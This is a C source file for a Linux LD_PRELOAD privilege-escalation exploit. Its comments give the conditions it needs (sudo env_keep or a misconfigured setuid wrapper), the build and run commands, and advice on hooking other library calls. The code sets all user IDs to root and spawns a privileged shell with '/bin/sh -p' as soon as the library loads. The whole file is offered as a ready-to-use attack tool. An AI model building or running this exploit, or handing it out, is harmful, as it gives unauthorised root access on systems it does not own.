/*
 * ld_preload_hook.c — Linux LD_PRELOAD privilege-escalation primitive.
 *
 * USE WHEN: a SUID-root binary (or any program running with elevated
 * privileges) preserves LD_PRELOAD — typically because /etc/sudoers has
 * `Defaults env_keep += "LD_PRELOAD"`, or because env filtering is
 * misconfigured on a custom setuid wrapper.
 *
 * MECHANISM:
 *   1. We override geteuid(); the dynamic linker resolves the symbol to
 *      our shared object first.
 *   2. Inside the override, we elevate the real/effective UID to 0
 *      via setuid(0) before returning.
 *   3. When the SUID program subsequently calls geteuid() (most do),
 *      the process is already root.
 *
 * BUILD:
 *   gcc -shared -fPIC -o /tmp/hook.so ld_preload_hook.c -ldl
 *
 * USE (sudo case, env_keep includes LD_PRELOAD):
 *   sudo LD_PRELOAD=/tmp/hook.so <permitted-binary>
 *
 * USE (custom suid wrapper):
 *   LD_PRELOAD=/tmp/hook.so /path/to/suid-binary
 *
 * If the target binary never calls geteuid(), hook a function it does
 * call (open, fopen, getpwuid, etc.) using the same pattern.
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void _init(void) {
    unsetenv("LD_PRELOAD");      /* prevent re-hooking child processes */
    setresuid(0, 0, 0);          /* real, effective, saved -> root */
    system("/bin/sh -p");        /* -p preserves the privilege we just won */
}

uid_t geteuid(void) {
    setresuid(0, 0, 0);
    return 0;
}
